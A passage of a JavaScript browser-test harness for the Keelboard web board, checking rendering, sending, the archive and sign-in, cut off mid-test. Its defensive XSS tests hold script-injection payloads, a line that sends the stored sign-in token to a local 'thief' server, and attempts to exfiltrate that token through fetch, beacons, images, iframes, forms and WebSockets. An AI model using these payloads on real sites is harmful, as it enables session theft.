// What the owner's page does in a real browser. `tests/page.rs` runs this and serves the board: one
// JSON line on stdout is a step for it, one line on stdin its result. It runs this more than once at a time,
// each with a board of its own, and tells each which check is next.

import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readdirSync, readFileSync } from "node:fs";
import { createServer } from "node:http";
import { createInterface } from "node:readline";
import { Browser, until } from "./browser.mjs";
import { calmChecks } from "./calm.mjs";
import { drawnChecks } from "./drawn.mjs";
import { endedChecks } from "./ended.mjs";
import { explainChecks } from "./explain.mjs";
import { homeChecks } from "./home.mjs";
import { httpsInFrontOf } from "./https.mjs";
import { languageChecks } from "./language.mjs";
import { keyChecks } from "./keys.mjs";
import { layoutChecks } from "./layout.mjs";
import { loadingChecks } from "./loading.mjs";
import { lowerChecks } from "./lower.mjs";
import { mediaChecks } from "./media.mjs";
import { pictureChecks } from "./pictures.mjs";
import { projectChecks } from "./projects.mjs";
import { removeChecks } from "./remove.mjs";
import { proposalChecks } from "./proposals.mjs";
import { roleChecks } from "./roles.mjs";
import { sessionChecks } from "./session.mjs";
import { severalChecks } from "./several.mjs";
import { sittingChecks } from "./sitting.mjs";
import { cardOf, part, templateChecks } from "./templates.mjs";
import { waitsChecks } from "./waits.mjs";
import { wayChecks } from "./way.mjs";
import { wakeChecks } from "./wake.mjs";

const replies = createInterface({ input: process.stdin })[Symbol.asyncIterator]();
/** The check that runs now, and since when. Whatever ends this too early, a crash included, both are told. */
let running = null;
process.on("exit", (code) => {
  if (code === 0) return;
  console.error(running ? `It was in the check "${running.name}" for ${ranFor()} s.` : "It was in no check.");
});
const ranFor = () => Math.round(process.uptime() - running.since);
/** Without its Rust side there is nothing left to test, and Chrome must not stay behind. */
process.stdin.on("end", () => {
  console.error("the board is gone");
  process.exit(1);
});
/** In seconds: for all checks together, and for one: the longest takes 35 s on a computer that is free. */
const [LIMIT, HANGS] = [300, 90];
setTimeout(() => {
  const why = running && ranFor() >= HANGS ? "this check hangs" : "none has failed here. Either the computer is too slow or too busy for all of them, or this check has just begun to hang";
  console.error(`the browser test takes longer than ${LIMIT} s: ${why}`);
  process.exit(1);
}, LIMIT * 1_000).unref();

async function board(step, fields = {}) {
  console.log(JSON.stringify({ do: step, ...fields }));
  return JSON.parse((await replies.next()).value);
}

const T1 = "2026-12-21T09:00:00Z";
const T2 = "2026-12-21T09:30:00Z";
const OPTIONS = [
  { key: "a", label: "Keep", detail: "One week of work." },
  { key: "b", label: "Remove", detail: "One hour of work." },
];
/** The same letters with another meaning. */
const SWAPPED = [{ key: "a", label: "Remove them all" }, { key: "b", label: "Keep" }];
const askOf = (id, more = {}) => ({
  title: `Title ${id}`, question: `Question ${id}?`, status: "open", createdAt: T1, role: "engineering",
  options: OPTIONS, recommended: "a", ...more,
});
/** `from` is what the agent's program says beside its role: its session, and what the page calls it. */
const push = (id, { from, ...more } = {}) => board("push", { id, from, ask: askOf(id, more) });
const answerTo = (id) => board("answer", { id });

const browser = await Browser.start();
let base;

/** Another service on this computer: what a stolen sign-in would go to. */
const thief = { got: [], cookies: [], connections: 0 };
const service = createServer((request, reply) => {
  thief.got.push(request.url.slice(1));
  thief.cookies.push(request.headers.cookie ?? "");
  reply.setHeader("Content-Type", "text/html");
  if (thief.plants) reply.setHeader("Set-Cookie", thief.plants);
  reply.end("<!doctype html><title>Another service</title>");
});
service.on("connection", () => thief.connections++);
await new Promise((ready) => service.listen(0, "127.0.0.1", ready));
service.unref();
thief.address = `http://127.0.0.1:${service.address().port}`;

/** A tab of a browser that is signed in. */
async function openTab(options) {
  const page = await browser.open(base, options);
  await page.before(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(await board("signed-in"))})`);
  return page;
}

/** A new board, and what it is to know beside the asks. */
async function fresh(fields) {
  base = await board("fresh", fields);
  return base;
}

/** A new board with these asks, and a tab that shows them. */
async function show(ids, options) {
  base = await board("fresh", { autoSend: options?.autoSend });
  for (const id of ids) await push(id);
  const page = await openTab(options);
  await page.load();
  await page.until("the asks show", `document.querySelectorAll(".card").length === ${ids.length}`);
  return page;
}

/** Expressions for one card, found by the title the owner sees. */
const card = (id) => `[...document.querySelectorAll("#open > .card")].find((c) => c.querySelector("h2").textContent.includes("Title ${id}"))`;
/** Its row in the list. In one column that of one that was put off stands below the open ask. */
const listed = (id) => `[...document.querySelectorAll(".item")].find((b) => b.querySelector(".title").textContent.includes("Title ${id}"))`;
/** What the owner can read of it now: its row, and the rest only while it is the open one. */
const text = (id) => `[${listed(id)}, ${card(id)}].filter((n) => n?.offsetParent).map((n) => n.innerText).join("\\n")`;
const says = (id, what) => `${text(id)}.includes(${JSON.stringify(what)})`;
const button = (id, name) => `[${listed(id)}, ...(${card(id)}?.querySelectorAll("button") ?? [])].find((b) => b?.offsetParent && b.innerText.includes(${JSON.stringify(name)}))`;
const expanded = (id) => `(${listed(id)}.ariaCurrent === "true" && ${card(id)}.offsetParent !== null)`;
const tagged = (id, tag) => `${listed(id)}?.querySelector(".tag").textContent === ${JSON.stringify(tag)}`;
const note = (id) => `${card(id)}.querySelector("textarea").value`;
const click = (page, id, name) => page.get(`${button(id, name)}.click()`);

async function open(page, id) {
  if (await page.get(expanded(id))) return;
  // What was sent is folded away until the owner opens it.
  await page.get(`${listed(id)}.offsetParent || QUIET.sent.turn()`);
  await click(page, id, "Title");
}

/** Chooses, writes and sends, as with a mouse. What else is prepared goes along. */
async function answer(page, id, choice, words) {
  await prepare(page, id, choice, words);
  await sendAll(page);
}

/** As a click does it, which takes the focus along. */
const sendAll = (page) => page.get(`document.getElementById("send-all").focus({ preventScroll: true }); document.getElementById("send-all").click()`);
const SEND = `document.getElementById("send-all").innerText`;

/** Chooses and writes, and doesn't send. */
async function prepare(page, id, choice, words) {
  await open(page, id);
  if (choice) await page.get(`${card(id)}.querySelector("input[value=${choice}]").click()`);
  await page.get(`${card(id)}.querySelector("textarea").focus()`);
  if (words) await page.type(words);
}

// ---- for sending by itself ----

/** The owner has to be away for so many seconds on a board of these checks, not 3 minutes. */
const SHORT = 2;
const NOTE = `document.getElementById("send-note").textContent`;
/** What a screen reader was told last. */
const HEARD = `document.getElementById("announcer").textContent`;
/** What stands beside the button: a few words in the zone, a box where there is room beside the asks. */
const TOLD = `["sent", "send-trouble"].map((id) => document.getElementById(id)).filter((n) => n.offsetParent).map((n) => n.innerText.replace(/\\s+/g, " ").trim()).join(" | ")`;
const sendings = (page) => page.requests.filter(({ url }) => url.endsWith("/api/answers")).length;
const seconds = (many) => new Promise((done) => setTimeout(done, many * 1_000));
/** How much of the button is full, from 0 to 1. */
const FILLED = `Number(document.getElementById("send-both").style.getPropertyValue("--filled"))`;
const byItself = (page) => press(page, "by-itself");
/** So long that a slow machine doesn't get there, and what brings it on: the owner has been away for `many` more seconds. */
const LONG = 60;
const away = (page, many) => page.get(`quietSince -= ${many * 1_000}; renderTime()`);

/** Signs of the owner as the browser reports them, below a short question: nothing there takes a click. */
const BESIDE = { x: 600 };
let pointerAt = 400;
const SIGNS = {
  mouse: (page) => page.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...BESIDE, y: (pointerAt += 3) }),
  wheel: (page) => page.send("Input.dispatchMouseEvent", { type: "mouseWheel", ...BESIDE, y: pointerAt, deltaX: 0, deltaY: 5 }),
  key: (page) => page.press("ArrowUp"),
  touch: async (page) => {
    await page.send("Input.dispatchTouchEvent", { type: "touchStart", touchPoints: [{ ...BESIDE, y: pointerAt }] });
    await page.send("Input.dispatchTouchEvent", { type: "touchEnd", touchPoints: [] });
  },
};

// ---- for the control ----

const size = (page, width, height = 700) =>
  page.send("Emulation.setDeviceMetricsOverride", { width, height, deviceScaleFactor: 1, mobile: width < 640 });
/** A window of a computer in which the page has one column. */
const NARROW = 740;
const ZONE = `document.getElementById("sending").getBoundingClientRect()`;
const HEAD = `document.activeElement.getBoundingClientRect()`;
const POPUP = `Boolean(document.getElementById("send-how").offsetParent)`;
const middle = (page, id) => page.get(`(() => {
  const { x, y, width, height } = document.getElementById("${id}").getBoundingClientRect();
  return { x: x + width / 2, y: y + height / 2 };
})()`);

async function tapAt(page, at) {
  await page.send("Input.dispatchTouchEvent", { type: "touchStart", touchPoints: [at] });
  await page.send("Input.dispatchTouchEvent", { type: "touchEnd", touchPoints: [] });
}
const tap = async (page, id) => tapAt(page, await middle(page, id));
const pointAt = (page, at) => page.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...at });

/** The zone is one row at the bottom edge, and nothing in it is cut, too small or over something else. */
async function oneRow(page, state) {
  const wrong = await page.get(`(() => {
    const box = (node) => node.getBoundingClientRect();
    const zone = document.getElementById("sending");
    const both = document.getElementById("send-both");
    const parts = ["send-trouble", "send-all", "send-self"].map((id) => document.getElementById(id)).filter((n) => n.offsetParent);
    const thumb = matchMedia("(pointer: coarse)").matches;
    return Object.entries({
      "not one row high": box(zone).height !== 57,
      "not at the edge": box(zone).left !== 0 || box(zone).right !== document.documentElement.clientWidth || box(zone).bottom !== innerHeight,
      "seen through": !/^rgb\\(/.test(getComputedStyle(zone).backgroundColor),
      "the page scrolls sideways": document.documentElement.scrollWidth > document.documentElement.clientWidth,
      "cut": [both, ...parts].some((n) => n.scrollWidth > n.clientWidth),
      "outside": parts.some((n) => box(n).left < 0 || box(n).right > box(zone).right || box(n).top < box(zone).top || box(n).bottom > box(zone).bottom),
      "one over another": parts.some((n, at) => at && box(n).left < box(parts[at - 1]).right),
      // A phone keeps the hover of the last tap, and the page's own one is as light as these words.
      "a tap leaves its colour": thumb && parts.some((n) => getComputedStyle(n).backgroundColor !== "rgba(0, 0, 0, 0)"),
      "too small for a thumb": thumb && parts.some((n) => box(n).height < 44 || box(n).width < 44),
    }).filter(([, is]) => is).map(([what]) => what);
  })()`);
  assert.deepEqual(wrong, [], state);
}

// ---- for an ask that was corrected ----

const CHANGED = "The question has changed since you marked this. Check that it still fits:";
/** What the card names as made for an older text. */
const oldParts = (id) => `(${card(id)}.querySelector("[data-part=corrected]").offsetParent ? [...${card(id)}.querySelectorAll("[data-part=oldParts] li")].map((li) => li.textContent) : [])`;
const isReady = (id) => `[...cards.values()].some((card) => card.root === ${card(id)} && card.prepared)`;

/** Sends an answer the board refuses: the page says why and keeps the text. */
async function sendRefused(page, id, why) {
  await answer(page, id, "b", `text for ${id}`);
  await page.until(`${id} is explained`, says(id, why));
  assert.equal(await page.get(note(id)), `text for ${id}`);
}

const DOOR = `document.getElementById("door").hidden === false`;

async function signIn(page, key) {
  await page.until("the form shows", `${DOOR} && document.getElementById("sign-in-send").disabled === false`);
  await page.get(`document.getElementById("key").focus(); document.getElementById("key").select()`);
  await page.type(key);
  await page.press("Enter");
}

// ---- for "Add a device" and the notice ----

const shows = (what) => `document.body.innerText.includes(${JSON.stringify(what)})`;
const press = (page, id) => page.get(`document.getElementById("${id}").click()`);
const LINK = `document.getElementById("device-link").textContent`;
const OFFER = `Boolean(document.getElementById("offer-send").offsetParent)`;
const NEWS = `Boolean(document.getElementById("news").offsetParent)`;
const BACKUPS = `(document.getElementById("backups").offsetParent ? document.getElementById("backups").innerText : "")`;
/** In place of the real one, which belongs to whoever runs the test. */
const CLIPBOARD = `Object.defineProperty(navigator, "clipboard", { value: { writeText: async (text) => { window.copied = text; } } })`;

async function linkOn(page) {
  await page.until("a link shows", LINK);
  return page.get(LINK);
}

async function send(path, body, signedIn) {
  const headers = { "Content-Type": "application/json", ...(signedIn && { Authorization: `Bearer ${signedIn}` }) };
  return fetch(`${base}/api/${path}`, { method: "POST", headers, body: JSON.stringify(body) });
}

/** Another browser signs in with the owner's key. */
const enter = async () => (await (await send("sign-in", { key: await board("key") })).json()).signIn;
const useLink = async (link) => (await send("sign-in", { code: new URL(link).hash.slice(1) })).status;
const newLink = async (by) => `${base}/#${(await (await send("device-code", {}, by)).json()).code}`;

/** What the board tells the browser of the bench. */
async function signInsOf(address) {
  const headers = { Authorization: `Bearer ${await board("signed-in")}` };
  return (await (await fetch(`${address}/api/board`, { headers })).json()).signIns;
}

/** Not in the address, the tab's history, the page or what it stores. */
async function noCodeLeft(page, link) {
  assert.equal(await page.get("location.href"), `${new URL(link).origin}/`);
  const { entries } = await page.send("Page.getNavigationHistory");
  assert.deepEqual(entries.filter(({ url }) => url.includes("kbd_")), []);
  const kept = `JSON.stringify([document.documentElement.outerHTML, { ...localStorage }, { ...sessionStorage }, history.state, document.cookie])`;
  assert.equal((await page.get(kept)).includes("kbd_"), false, "the code is still in the page");
}

const QR_HASHES = [
  [63, "e682016daafa"], [84, "9b344ed85188"], [85, "a89c43c92165"], [106, "4e189ae53976"], [107, "9105b9febd66"],
  [122, "018f0e292548"], [123, "c3c367257494"], [152, "77e8b85accee"], [153, "5fc46eb59f86"], [180, "1fffe671a27e"],
  [181, "15d131b220a3"], [213, "c8031b0a3fde"], [214, "6085335b6d76"], [251, "4f287fe67bcd"], [252, "f8544f8e7758"],
  [287, "549a8c57af8e"], [288, "d550acba85dd"], [331, "53b1e28f414a"], [332, "9901895b9768"], [362, "ca76b30f19ba"],
  [363, "14c576ae7384"], [412, "d3ed3fd39099"],
];

/** An answer that doesn't come from this tab, but from the page on another device, which has read the board just now. */
async function sendAnswer(id, fields, { byProgram = false } = {}) {
  const headers = { "Content-Type": "application/json", "Keelboard-Page": "1", Authorization: `Bearer ${await board("signed-in")}` };
  const { asks } = await (await fetch(`${base}/api/board`, { headers })).json();
  const { version } = asks.find((ask) => ask.id === id);
  const body = JSON.stringify({ ...fields, for: T1, askVersion: version });
  if (byProgram) delete headers["Keelboard-Page"];
  const reply = await fetch(`${base}/api/asks/${encodeURIComponent(id)}/answer`, { method: "POST", headers, body });
  assert.equal(reply.status, 200);
}

// ---- for what becomes of an answer ----

/** An agent with a token of its own. `listen` waits for the owner as a program does, until `hangUp`. */
async function agentOf(role) {
  const headers = { Authorization: `Bearer ${await board("agent", { role })}` };
  const at = base;
  const inbox = async (query = "", signal = undefined) =>
    (await fetch(`${at}/api/agent/inbox${query}`, { headers, signal })).json();
  return {
    inbox,
    async listen() {
      const { cursor } = await inbox();
      const line = new AbortController();
      const heard = inbox(`?since=${cursor}`, line.signal).catch(() => null);
      return { heard, hangUp: () => line.abort() };
    },
  };
}

const LISTENS = "An agent is listening for your answer.";
const NOBODY = "No agent is listening right now. The board keeps your answer until one asks for it.";
const top = (page, id) => page.get(`Math.round(${card(id)}.getBoundingClientRect().top) + 0`);
async function visit(page, hidden) {
  await page.get(`Object.defineProperty(document, "hidden", { value: ${hidden}, configurable: true });
    document.dispatchEvent(new Event("visibilitychange"))`);
}

/** The owner goes to another tab and comes back. What ends before the page has read the board anew is in its table already. */
async function comeBack(page) {
  await visit(page, true);
  await visit(page, false);
  await page.until("it has read the board anew", "!arrived");
}

/** Answered and settled. */
async function settled(id, { record, note: words = "", ...ask } = {}) {
  await push(id, ask);
  await sendAnswer(id, { choice: "a", note: words });
  await board("settle", { id, record });
}

// ---- the archive ----

const COUNT = `document.getElementById("archive-link").innerText.replace(/\\s+/g, " ")`;
const ROWS = `[...document.querySelectorAll("#archive-rows tr")]`;
const TITLES = `(document.getElementById("archive-table").offsetParent ? ${ROWS}.map((r) => r.querySelector(".title").textContent).join() : "")`;
const row = (id) => `${ROWS}.find((r) => r.querySelector(".title").textContent.includes("Title ${id}"))`;
/** Without the line that says how the answer came: tests/page/home.mjs has that one. */
const cells = (id) => `[...${row(id)}.cells].slice(1).map((c) => c.innerText.replace(c.querySelector(".trace")?.innerText ?? "", "").trim())`;
const picked = (id) => `${row(id)}.querySelector("input").checked`;
const pick = (page, id) => page.get(`${row(id)}.querySelector("input").click()`);
const HEADING = `document.getElementById("archive-title").textContent`;
const SAID = `document.getElementById("archive-said").textContent.trim()`;
const STATE = `document.getElementById("archive-state").textContent`;
const off = (id) => `document.getElementById("archive-${id}").disabled`;
const ASKED = `(document.getElementById("question").open ? document.getElementById("question").innerText : "")`;
const yes = (page) => press(page, "question-yes");
const NO_REPLY = "No reply from the board. Once it is back, this page shows whether it was done.";

/** Goes to an address of the page as a link does. */
const go = (page, hash) => page.get(`location.hash = ${JSON.stringify(hash)}`);

/** A new board on which these asks have ended, the last one last, and a tab that shows them. */
async function showArchive(ids, options) {
  base = await board("fresh");
  for (const id of ids) await settled(id);
  const page = await openTab(options);
  page.url = `${base}/#archive`;
  await page.load();
  await page.until("the table shows", `${ROWS}.length === ${ids.length}`);
  return page;
}

async function deletePicked(page) {
  await press(page, "archive-delete");
  await yes(page);
}

/** While it is held the page doesn't learn what happens elsewhere. Other requests go to `answer`. */
async function holdBoard(page, answer = () => null) {
  let line = null;
  const poll = {
    hold: async () => {
      line = new Promise((done) => (poll.release = () => ((line = null), done(null))));
      await page.get("round.abort()");
    },
  };
  await page.intercept(`${base}/api/*`, (request) => (request.url.includes("/api/board") ? line : answer(request)));
  return poll;
}

/** The owner reopens it in another browser. */
async function reopenElsewhere(id) {
  const signedIn = await board("signed-in");
  const { asks } = await (await fetch(`${base}/api/board`, { headers: { Authorization: `Bearer ${signedIn}` } })).json();
  const { settledAt } = asks.find((ask) => ask.id === id);
  assert.equal((await send(`asks/${id}/reopen`, { endedAt: settledAt }, signedIn)).status, 204);
}

/** Reopened elsewhere, answered anew and settled: another end. */
async function endAnew(id) {
  await reopenElsewhere(id);
  await sendAnswer(id, { choice: "b" });
  await board("settle", { id });
}

// ---- hostile text ----

const HOSTILE = ["name", "title", "question", "why", "blocks", "context", "code", "heading", "head", "cell", "item", "bold", "inline", "label", "detail", "picture", "download", "missing", "record", "reason", "note"];
const payload = (field) => `<img src=x onerror="pwn('${field}')"><b>\u202E${field}</b>`;
const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

/** Gives back what the hostile text would steal. */
async function hostileBoard() {
  base = await board("fresh", { name: payload("name") });
  thief.got.length = 0;
  const steal = `fetch('${thief.address}/'+localStorage.getItem('keelboard.sign-in'),{mode:'no-cors'})`;
  const picture = await board("blob", { type: "image/png", bytes: [...Buffer.from(PNG, "base64")] });
  const download = await board("blob", { type: "text/html", bytes: [...Buffer.from("<script>pwn('file')</script>")] });
  const missing = await board("blob", { type: "image/gif", bytes: [0] });
  const wide = "w".repeat(400);
  const ask = {
    title: payload("title"),
    question: payload("question"),
    why: payload("why"),
    blocks: `${payload("blocks")} ${wide}`,
    context: [`${payload("context")}<img src=x onerror="${steal}">`, `${wide}\n\`\`\`\n${payload("code")}\n\`\`\``, `javascript:pwn('link') **${payload("bold")}** \`${payload("inline")}\`\n# ${payload("heading")}\n|${payload("head")}|\n|-|\n|${payload("cell")}|\n- ${payload("item")}\n- [x](javascript:pwn('link'))`, "</p></section><script>pwn('script')</script>"],
    options: [{ key: "a", label: payload("label"), detail: payload("detail") }, { key: "b", label: wide }],
    files: [
      { name: payload("picture"), url: picture },
      { name: payload("download"), url: download },
      { name: payload("missing"), url: missing },
    ],
    data: { hidden: true },
  };
  await push("hostile", ask);
  await settled("recorded", { ...ask, record: payload("record"), note: payload("note") });
  await push("taken-back", { title: payload("title") });
  await board("withdraw", { id: "taken-back", reason: payload("reason") });
  await board("lose", { url: missing });
  // The card then names the option in its heading too.
  await sendAnswer("hostile", { choice: "a" });
  return board("signed-in");
}

/** Loads the hostile board and gives back the fields whose text ran as code. */
async function whatRan(page) {
  await page.before("window.ran = []; window.pwn = (field) => window.ran.push(field);");
  await page.load();
  await page.until("the ask shows", `document.querySelector(".card")`);
  // An image that fails does so after the page is there.
  await new Promise((done) => setTimeout(done, 500));
  return page.get("window.ran");
}

/** Goes through the archive, its question included, and gives back all that it showed. */
async function walkArchive(page) {
  let shown = "";
  for (const hash of ["#archive", "#archive/recorded", "#archive/taken-back"]) {
    await go(page, hash);
    await page.until("it shows", `!document.getElementById("archive-view").hidden && !document.getElementById("archive-actions").hidden`);
    if (hash === "#archive") await press(page, "archive-all");
    await press(page, "archive-delete");
    await new Promise((done) => setTimeout(done, 300));
    assert.equal(await page.get("document.documentElement.scrollWidth <= innerWidth"), true, `${hash} scrolls sideways`);
    shown += await page.get("document.body.textContent");
    await press(page, "question-no");
  }
  return shown;
}

const checks = {
  async "code in a text stands as it is, and stays text"() {
    base = await board("fresh");
    const drawing = `+----+\n|  x |<b onclick=pwn()>\n\n+----+${"-".repeat(300)}`;
    await push("one", { context: [`Wide:\n\`\`\`\n${drawing}\n\`\`\`\nand more`, "~~~~js\n```\n~~~~", " ```sh\n # `a`\n ``` \nA **b**\n```\nno **end**", "```\nAdd:\n    ```\n    x\n    ```\n```\n- a\n     ```\n     z\n     ```\n```x``` **y**"] });
    const page = await openTab({ phone: true });
    await page.load();
    await page.until("the ask shows", card("one"));
    const seen = await page.get(`[...${card("one")}.querySelectorAll('[data-part="context"] > *')].map((n) => n.querySelector("pre") ?? n).map((n) => [n.tagName, n.textContent])`);
    assert.deepEqual(seen, [["P", "Wide:"], ["PRE", drawing], ["P", "and more"], ["PRE", "```"], ["PRE", " # `a`"], ["P", "A **b**\n```\nno **end**"], ["PRE", "Add:\n    ```\n    x\n    ```"], ["P", "- a"], ["PRE", "     z"], ["P", "x y"]]);
    const { font, space } = await page.get(`(({ fontFamily, whiteSpace }) => ({ font: fontFamily, space: whiteSpace }))(getComputedStyle(${card("one")}.querySelector("pre")))`);
    assert(font.includes("monospace") && space === "pre", `${font}, ${space}`);
    assert.equal(await page.get("document.documentElement.scrollWidth <= innerWidth"), true, "the page scrolls sideways");
    return page;
  },

  async "hostile text stays text, in every field and at phone width"() {
    await hostileBoard();
    const page = await openTab({ phone: true });
    assert.deepEqual(await whatRan(page), []);
    assert.deepEqual(thief.got, [], "the sign-in left the page");
    assert.equal(await page.get(`document.querySelector("#list-sent .tag").textContent`), `Answered: ${payload("label")}`);
    await page.get(`document.querySelector("#list-sent .item").click()`);
    const frame = await browser.frameIn(page);
    await frame.until("the picture loads", "document.images[0]?.naturalWidth === 1");
    assert.equal(await frame.get(`document.images.length + document.querySelectorAll("b").length`), 1, "only the picture itself");
    const shown = (await page.get("document.body.textContent")) + (await frame.get("document.body.textContent"));
    assert(shown.includes("Data from the agent"));
    assert.equal(await page.get(`document.querySelectorAll("b, #list script, #open script, .card iframe").length`), 0);
    assert.equal(await page.get(`document.images.length`), 0, "the page draws a file itself");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    const all = shown + (await walkArchive(page));
    for (const field of HOSTILE) assert(all.includes(payload(field)), `${field} isn't shown as it was written`);
    assert.equal(await page.get(`document.querySelectorAll("b, main script, main iframe, dialog b").length`), 0);
    assert.deepEqual(await page.get("window.ran"), []);
    assert.deepEqual(thief.got, [], "the sign-in left the page");
    assert.deepEqual(page.problems.filter((p) => /policy|trusted/i.test(p ?? "")), []);
    return page;
  },

  async "the same text runs where the page uses innerHTML, and the policy alone stops that too"() {
    const stolen = await hostileBoard();
    const html = await (await fetch(base)).text();
    const files = { "/": { type: "text/html", body: html } };
    const scripts = [...html.matchAll(/<script src="([^"]+)"/g)].map(([, path]) => path);
    for (const path of scripts) {
      const script = await (await fetch(`${base}${path}`)).text();
      const careless = script.replaceAll("textContent:", "innerHTML:").replaceAll(".textContent =", ".innerHTML =");
      files[path] = { type: "text/javascript", body: careless };
    }
    const replace = (paths) => ({ url }) => {
      const { pathname } = new URL(url);
      return paths.includes(pathname) ? files[pathname] : null;
    };
    const page = await openTab();
    await page.intercept(`${base}/*`, replace([...scripts, "/"]));
    const all = await whatRan(page);
    assert(all.filter((field) => field === "label").length >= 2, "in the option and in the list");
    await walkArchive(page);
    const ran = new Set(await page.get("window.ran"));
    // The name of a picture shows only in the frame of the gallery: tests/page/media.mjs.
    assert.deepEqual(HOSTILE.filter((field) => !ran.has(field)), ["picture"], "fields this test can't see");

    await until("the sign-in is stolen", () => thief.got.includes(stolen));
    thief.got.length = 0;

    const guarded = await openTab();
    await guarded.before("window.ran = []; window.pwn = (f) => window.ran.push(f);");
    await guarded.intercept(`${base}/*`, replace(scripts));
    await assert.rejects(guarded.load(), /TrustedHTML/);
    await until("the policy refuses", () => guarded.problems.some((problem) => /TrustedHTML/.test(problem)));
    assert.deepEqual(await guarded.get("window.ran"), []);
    await page.close();
    // And if a script did run: it can read the sign-in, but these ways out are shut.
    await guarded.get(`(() => {
      const to = "${thief.address}/" + localStorage.getItem("keelboard.sign-in");
      fetch(to, { mode: "no-cors" }).catch(() => {});
      navigator.sendBeacon(to);
      new Image().src = to;
      const add = (tag, props) => document.body.append(Object.assign(document.createElement(tag), props));
      add("link", { rel: "stylesheet", href: to });
      add("iframe", { src: to });
      add("form", { action: to, method: "post", id: "out" });
      document.getElementById("out").submit();
      try { new WebSocket(to.replace("http", "ws")); } catch {}
    })()`);
    await until("the policy refuses each", () => ["connect-src", "img-src", "style-src", "form-action", "frame-src"]
      .every((rule) => guarded.problems.some((problem) => problem?.includes(rule))));
    await new Promise((done) => setTimeout(done, 300));
    assert.deepEqual(thief.got, [], "the sign-in left the page");
    // The browser reports these as requests too, before it refuses them.
    guarded.requests = guarded.requests.filter(({ url }) => !url.includes(thief.address.slice("http".length)));
    return guarded;
  },

  async "a file address that isn't a stored file is never used, and an instant poll is no busy loop"() {
    base = await board("fresh");
    const files = ["javascript:pwn()", "https://evil.example/x.png", "//evil.example/x", "/_blob/../api/board", "data:text/html,x", `/#kbd_${"0".repeat(64)}`]
      .flatMap((url) => ["picture", "sound", "video", "download", "other"].map((kind) => ({ name: "bad", url, kind })));
    const asks = [{ id: "x", ...askOf("x", { files }) }];
    const body = JSON.stringify({ name: null, now: T2, cursor: 1, asks, answers: {} });
    const page = await openTab();
    await page.intercept(`${base}/api/board*`, () => ({ body }));
    await page.load();
    await page.until("the ask shows", `${card("x")}`);
    assert.equal(await page.get(`${text("x")}.split("File no longer on the board").length - 1`), files.length);
    assert.equal(await page.get(`document.querySelectorAll(".card [src], .card [href]:not([data-part=toArchive])").length`), 0);
    await new Promise((done) => setTimeout(done, 2_500));
    const polls = page.requests.filter(({ url }) => url.includes("/api/board")).length;
    assert(polls <= 5, `${polls} polls in under 3 s`);
    return page;
  },

  /** The clip: 20 s of one colour and of silence, made with ffmpeg. The board stores it as each type. */
  async "a sound and a video in mp4 play, and the owner can jump in them"() {
    const bytes = [...readFileSync(new URL("clip.mp4", import.meta.url))];
    base = await board("fresh");
    const files = [];
    for (const type of ["audio/mp4", "video/mp4"]) files.push({ name: type, url: await board("blob", { type, bytes }) });
    await push("clip", { files });
    const page = await openTab();
    await page.load();
    await page.until("the ask shows", card("clip"));
    await open(page, "clip");
    const frame = await browser.frameIn(page);
    for (const tag of ["audio", "video"]) {
      const player = `document.querySelector("${tag}")`;
      await frame.until(`the ${tag} is there`, `${player}?.readyState >= 1`);
      assert.equal(await frame.get(`Math.round(${player}.duration)`), 20);
      // Without ranges the browser puts the player back to the start.
      await frame.get(`${player}.currentTime = 15`);
      await frame.until(`the ${tag} is at 15 s`, `!${player}.seeking && ${player}.currentTime === 15 && ${player}.readyState >= 2`);
      // No browser plays sound that nobody has asked for.
      await frame.send("Runtime.evaluate", { expression: `void ${player}.play()`, userGesture: true });
      await frame.until(`the ${tag} plays on from there`, `${player}.currentTime > 15.2`);
      await frame.get(`${player}.pause()`);
    }
    // The icons of the browser's own player; the policy lets the page itself load none.
    page.requests = page.requests.filter(({ url }) => !url.startsWith("data:image/svg+xml"));
    return page;
  },

  // ---- signing in and out ----

  async "a board without a key says what to run, and the key that makes opens it"() {
    base = await board("fresh");
    await push("one");
    await board("no-key");
    const page = await browser.open(base, { phone: true });
    await page.load();
    await page.until("the page says so", `document.body.innerText.includes("This board has no owner's key yet.")`);
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    const small = `[...document.querySelectorAll("button, summary, select, #key")].filter((b) => b.offsetParent && b.offsetHeight < 44).length`;
    assert.equal(await page.get(small), 0, "too small for a thumb");
    const command = `document.getElementById("copy-command").innerText`;
    const start = "docker exec keelboard keelboard owner-key --copy | ";
    const programs = { mac: "pbcopy", wayland: "wl-copy", x11: "xclip -sel clip", windows: "clip" };
    for (const [system, program] of Object.entries(programs)) {
      await page.get(`(() => {
        const choice = document.getElementById("system");
        choice.value = "${system}";
        choice.dispatchEvent(new Event("change"));
      })()`);
      assert.equal(await page.get(command), start + program);
      assert.equal(await page.get(`document.body.innerText.includes("hasn't been tried")`), system === "windows");
      assert.equal(await page.get("document.documentElement.scrollWidth"), 375, `${system} scrolls sideways`);
    }
    assert(await page.get(`document.body.innerText.includes("If yours has another name, put that there.")`));
    assert.equal(await page.get(`document.body.textContent.includes("Title one")`), false, "an ask shows");
    await board("new-key");
    await signIn(page, await board("key"));
    await page.until("the board shows", card("one"));
    return page;
  },

  async "the page picks the command for the system it runs on"() {
    base = await board("fresh");
    const agent = (system) => `Mozilla/5.0 (${system}) AppleWebKit/537.36`;
    const cases = [
      ["macOS", "MacIntel", agent("Macintosh"), "mac"],
      ["", "Win32", agent("Windows NT 10.0"), "windows"],
      ["Linux", "Linux x86_64", agent("X11; Linux x86_64"), "wayland"],
      ["", "Linux armv81", agent("Linux; Android 16"), "mac"],
      ["", "iPhone", agent("iPhone"), "mac"],
    ];
    let page;
    for (const [brand, platform, userAgent, system] of cases) {
      await page?.close();
      page = await browser.open(base);
      const told = { userAgentData: { platform: brand }, platform, userAgent };
      await page.before(`for (const [name, value] of Object.entries(${JSON.stringify(told)}))
        Object.defineProperty(navigator, name, { value });`);
      await page.load();
      await page.until("the form shows", DOOR);
      assert.equal(await page.get(`document.getElementById("system").value`), system, userAgent);
    }
    return page;
  },

  async "the owner's key signs in, and stays in no address, history, storage or text"() {
    base = await board("fresh");
    await push("one");
    const key = await board("key");
